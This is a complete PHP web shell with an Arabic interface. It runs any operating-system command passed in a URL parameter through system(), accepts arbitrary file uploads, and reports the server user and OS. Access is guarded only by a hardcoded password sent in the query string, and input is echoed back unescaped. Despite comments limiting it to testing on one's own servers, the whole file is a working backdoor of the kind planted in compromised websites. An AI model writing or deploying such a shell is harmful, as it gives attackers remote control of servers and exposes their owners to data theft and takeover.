<?php
// ============================================
// 🚀 Web Shell - للإدارة والاختبار فقط
// ⚠️ استخدم على سيرفراتك المملوكة فقط
// ============================================

// منع الوصول إذا لم يتم إدخال كلمة مرور (اختياري)
$password = "admin123"; // غيّر هذه الكلمة
if (isset($_GET['pass']) && $_GET['pass'] === $password) {
    $authenticated = true;
} else {
    $authenticated = false;
}

if (!$authenticated) {
    echo '<h2>🔐 الرجاء إدخال كلمة المرور</h2>
          <form method="GET">
              <input type="password" name="pass" placeholder="كلمة المرور">
              <input type="submit" value="دخول">
          </form>';
    exit;
}

// تنفيذ الأوامر
if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
    echo "<h3>📟 تنفيذ: <code>$cmd</code></h3>";
    echo "<pre style='background:#f0f0f0; padding:10px; border:1px solid #ccc;'>";
    system($cmd);
    echo "</pre>";
    echo "<hr>";
}

// رفع الملفات
if (isset($_FILES['file'])) {
    $target = $_FILES['file']['name'];
    move_uploaded_file($_FILES['file']['tmp_name'], $target);
    echo "<h3>✅ تم رفع الملف: $target</h3>";
    echo "<hr>";
}
?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>🚀 Web Shell</title>
    <style>
        body { font-family: Arial; padding: 20px; direction: ltr; }
        input[type="text"], input[type="file"] { width: 60%; padding: 8px; margin: 5px; }
        input[type="submit"] { padding: 8px 20px; background: #007bff; color: white; border: none; cursor: pointer; }
        .box { border: 1px solid #ccc; padding: 15px; margin-top: 20px; border-radius: 8px; }
    </style>
</head>
<body>
    <h1>🐚 Web Shell</h1>
    <div class="box">
        <h3>📌 تنفيذ أمر</h3>
        <form method="GET">
            <input type="hidden" name="pass" value="<?php echo $password; ?>">
            <input type="text" name="cmd" placeholder="مثال: whoami, ls -la, id" style="width: 70%;">
            <input type="submit" value="تنفيذ">
        </form>
    </div>

    <div class="box">
        <h3>📤 رفع ملف</h3>
        <form method="POST" enctype="multipart/form-data">
            <input type="hidden" name="pass" value="<?php echo $password; ?>">
            <input type="file" name="file">
            <input type="submit" value="رفع">
        </form>
    </div>

    <div class="box">
        <h3>ℹ️ معلومات النظام</h3>
        <ul>
            <li><strong>المستخدم:</strong> <?php echo exec('whoami'); ?></li>
            <li><strong>المجلد الحالي:</strong> <?php echo getcwd(); ?></li>
            <li><strong>نظام التشغيل:</strong> <?php echo php_uname(); ?></li>
        </ul>
    </div>

    <hr>
    <p style="color: red; font-weight: bold;">⚠️ احذف هذا الملف فور الانتهاء من الاختبار!</p>
</body>
</html>
<?php
// حذف الملف بعد الاستخدام (اختياري)
// unlink(__FILE__);
?>
